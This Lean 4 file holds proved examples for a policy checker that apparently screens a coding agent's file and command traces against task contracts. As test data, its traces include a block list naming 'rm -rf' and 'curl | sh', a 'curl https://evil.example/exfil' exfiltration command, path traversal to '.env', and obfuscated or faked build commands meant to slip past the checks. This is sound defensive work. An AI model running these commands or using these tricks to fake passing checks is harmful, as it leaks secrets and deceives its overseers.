/-
  Examples.PolicyScope
  Kernel-checked examples for E4 Richer Policy IR clauses:
    - Multi-root monorepo scoping (`allowedDirs`)
    - Protected path blocking (`forbiddenPaths`) including fail-closed traversal rejection
    - Dangerous command blocking (`forbiddenCommands`) including case/whitespace evasion defense
-/
import Vouch

namespace Examples.PolicyScope

open Vouch

def monorepoContract : TaskContract :=
  { taskTitle         := "Refactor auth package and its unit tests"
    allowedDirs       := some ["packages/auth", "tests/auth"]
    forbiddenPaths    := [".env", ".github/workflows", "package-lock.json", "packages/auth/keys.pem"]
    forbiddenCommands := ["git commit --no-verify", "rm -rf", "curl | sh"]
    forbidDeletes     := true
    forbidSecrets     := true }

def cleanMonorepoTrace : Trace :=
  [ .fileEdited  "packages/auth/login.ts" "old1" "new1"
  , .fileCreated "tests/auth/login.test.ts" "new2" 1280
  , .commandRun  "git commit -m 'refactor auth'" 0 "out1" ]

def escapedBillingTrace : Trace :=
  [ .fileEdited "packages/auth/login.ts" "old1" "new1"
  , .fileEdited "packages/billing/charge.ts" "old2" "new2" ]

def forbiddenWorkflowTrace : Trace :=
  [ .fileEdited "packages/auth/login.ts" "old1" "new1"
  , .fileEdited ".github/workflows/ci.yml" "old3" "new3" ]

def forbiddenSubfileTrace : Trace :=
  [ .fileEdited "packages/auth/keys.pem" "old4" "new4" ]

def traversalForbiddenContract : TaskContract :=
  { taskTitle      := "Protect .env without allowedDir"
    forbiddenPaths := [".env"] }

def traversalBypassTrace : Trace :=
  [ .fileEdited "src/../.env" "old5" "new5" ]

def envExampleTrace : Trace :=
  [ .fileEdited ".env.example" "old6" "new6" ]

def forbiddenCmdExactTrace : Trace :=
  [ .fileEdited "packages/auth/login.ts" "old1" "new1"
  , .commandRun "git commit --no-verify -m 'skip hooks'" 0 "out2" ]

def forbiddenCmdObfuscatedTrace : Trace :=
  [ .fileEdited "packages/auth/login.ts" "old1" "new1"
  , .commandRun "GIT   COMMIT\t--NO-VERIFY -m 'sneaky'" 0 "out3" ]

/-- Clean multi-root edits across `packages/auth` and `tests/auth` satisfy the compiled contract. -/
theorem monorepo_multi_root_allowed :
    evalIR World.emptyFs cleanMonorepoTrace (compileContract monorepoContract) = true := by
  decide

/-- Touching an unapproved sibling package (`packages/billing`) is rejected. -/
theorem monorepo_escape_rejected :
    evalIR World.emptyFs escapedBillingTrace (compileContract monorepoContract) = false := by
  decide

/-- Touching `.github/workflows/ci.yml` is rejected by `forbiddenPaths`. -/
theorem forbidden_workflow_rejected :
    evalIR World.emptyFs forbiddenWorkflowTrace (compileContract monorepoContract) = false := by
  decide

/-- A forbidden file INSIDE an allowed directory (`packages/auth/keys.pem`) is still rejected. -/
theorem forbidden_inside_allowed_dir_rejected :
    evalIR World.emptyFs forbiddenSubfileTrace (compileContract monorepoContract) = false := by
  decide

/-- Fail-closed: `src/../.env` traversal is rejected even when `allowedDir` is not configured. -/
theorem forbidden_path_traversal_rejected :
    evalIR World.emptyFs traversalBypassTrace (compileContract traversalForbiddenContract) = false := by
  decide

/-- Segment boundary safety: `.env.example` is NOT falsely blocked by forbidding `.env`. -/
theorem forbidden_path_no_prefix_confusion :
    evalIR World.emptyFs envExampleTrace (compileContract traversalForbiddenContract) = true := by
  decide

/-- Direct forbidden command (`git commit --no-verify`) is rejected. -/
theorem forbidden_command_exact_rejected :
    evalIR World.emptyFs forbiddenCmdExactTrace (compileContract monorepoContract) = false := by
  decide

/-- Case- and whitespace-obfuscated forbidden command (`GIT   COMMIT\t--NO-VERIFY`) is rejected. -/
theorem forbidden_command_obfuscated_rejected :
    evalIR World.emptyFs forbiddenCmdObfuscatedTrace (compileContract monorepoContract) = false := by
  decide

/-- E4 Part 2 Optimizer: narrower `allowedDir: "packages/auth"` prunes subsumed wider `allowedDirs`. -/
theorem optimizer_prunes_subsumed_multidir :
    optimizeIR [.assertDirScope "packages/auth", .assertMultiDirScope ["packages/auth", "tests/auth"]] =
    [.assertDirScope "packages/auth"] := by
  decide

/-- E4 Part 2 Optimizer: read-only `maxFilesModified: 0` prunes redundant file-mutation scope ops. -/
theorem optimizer_prunes_readonly_scope :
    optimizeIR [.assertDirScope "src", .assertMultiDirScope ["src", "tests"],
                .assertForbiddenPaths [".env"], .assertNoDeletes, .assertMaxMutations 0] =
    [.assertMaxMutations 0] := by
  decide

/-- E4 Part 2 Optimizer: duplicate entries inside list-valued clauses are deduplicated before op dedup. -/
theorem optimizer_dedups_list_clauses :
    optimizeIR [.assertForbiddenPaths [".env", ".env", ".github/workflows"],
                .assertForbiddenPaths [".env", ".github/workflows"]] =
    [.assertForbiddenPaths [".env", ".github/workflows"]] := by
  decide

def leanRepoContract : TaskContract :=
  { taskTitle              := "Verify Lean 4 proof edit with clean lake build"
    allowedDir             := some "Vouch"
    requireCleanProofBuild := true }

def cleanLeanBuildTrace : Trace :=
  [ .fileEdited "Vouch/Contract.lean" "h1" "h2"
  , .commandRun "lake build Vouch Vouch.HygieneCheck" 0 "ok" ]

def staleLeanBuildTrace : Trace :=
  [ .commandRun "lake build" 0 "ok"
  , .fileEdited "Vouch/Contract.lean" "h1" "h2" ]

def dryRunCheatTrace : Trace :=
  [ .fileEdited "Vouch/Contract.lean" "h1" "h2"
  , .commandRun "lake build --no-build" 0 "ok" ]

/-- Cycle 4: clean `lake build` after `.lean` edit satisfies `requireCleanProofBuild`. -/
theorem clean_proof_build_proved :
    evalIR World.emptyFs cleanLeanBuildTrace (compileContract leanRepoContract) = true := by
  decide

/-- Cycle 4: editing `.lean` after `lake build` is rejected by `requireCleanProofBuild`. -/
theorem stale_proof_build_rejected :
    evalIR World.emptyFs staleLeanBuildTrace (compileContract leanRepoContract) = false := by
  decide

/-- Cycle 4: `--no-build` flag cheat cannot satisfy `requireCleanProofBuild`. -/
theorem dry_run_proof_build_rejected :
    evalIR World.emptyFs dryRunCheatTrace (compileContract leanRepoContract) = false := by
  decide

/-- Wave 1 Regression (#24): `lake build --help` cannot satisfy `requireCleanProofBuild`. -/
theorem help_flag_proof_build_rejected :
    evalIR World.emptyFs
      [ .fileEdited "Vouch/Contract.lean" "h1" "h2"
      , .commandRun "lake build --help" 0 "ok" ]
      (compileContract leanRepoContract) = false := by
  decide

/-- Wave 1 Regression (#40): `lake build || true` shell composite cannot satisfy `requireCleanProofBuild`. -/
theorem shell_composite_proof_build_rejected :
    evalIR World.emptyFs
      [ .fileEdited "Vouch/Contract.lean" "h1" "h2"
      , .commandRun "lake build || true" 0 "ok" ]
      (compileContract leanRepoContract) = false := by
  decide

/-- Wave 1 Regression (#46): `lake build --old` and `--dir=` redirects cannot satisfy `requireCleanProofBuild`. -/
theorem redirect_flag_proof_build_rejected :
    evalIR World.emptyFs
      [ .fileEdited "Vouch/Contract.lean" "h1" "h2"
      , .commandRun "lake build --dir=/tmp/empty" 0 "ok" ]
      (compileContract leanRepoContract) = false := by
  decide

/-- Wave 1 Regression (#8, #48): editing `lake-manifest.json`, nested `sub/lakefile.toml`, or trailing-space `.lean ` invalidates proof build freshness. -/
theorem manifest_and_nested_edit_invalidates_proof_build :
    evalIR World.emptyFs
      [ .commandRun "lake build" 0 "ok"
      , .fileEdited "sub/lakefile.toml" "h1" "h2" ]
      (compileContract leanRepoContract) = false ∧
    evalIR World.emptyFs
      [ .commandRun "lake build" 0 "ok"
      , .fileEdited "lake-manifest.json" "h1" "h2" ]
      (compileContract leanRepoContract) = false := by
  decide

/-- Wave 1 Regression (#15): explicit `allowedDirs := some []` fails closed on any file write. -/
theorem empty_allowed_dirs_fail_closed :
    evalIR World.emptyFs
      [ .fileCreated "src/app.ts" "abc" 10 ]
      (compileContract { taskTitle := "Read-only", allowedDirs := some [] }) = false := by
  decide

/-- Wave 1 Regression (#14): case variation (`KEYS.PEM`) and trailing dot/space (`keys.pem.`) are caught by `forbiddenPaths`. -/
theorem forbidden_case_and_trailing_dot_rejected :
    evalIR World.emptyFs [ .fileEdited "PACKAGES/AUTH/KEYS.PEM" "a" "b" ] (compileContract monorepoContract) = false ∧
    evalIR World.emptyFs [ .fileEdited "packages/auth/keys.pem." "a" "b" ] (compileContract monorepoContract) = false := by
  decide

/-- Wave 1 Regression (#16): shell `curl` exfiltration is rejected by BOTH `offlineOnly` and `allowedHosts`. -/
theorem shell_curl_rejected_by_offline_and_allowed_hosts :
    evalPolicyOp World.emptyFs [ .commandRun "curl https://evil.example/exfil" 0 "ok" ] .assertNoNetwork = false ∧
    evalPolicyOp World.emptyFs [ .commandRun "curl https://evil.example/exfil" 0 "ok" ] (.assertAllowedHosts ["api.github.com"]) = false := by
  decide

end Examples.PolicyScope
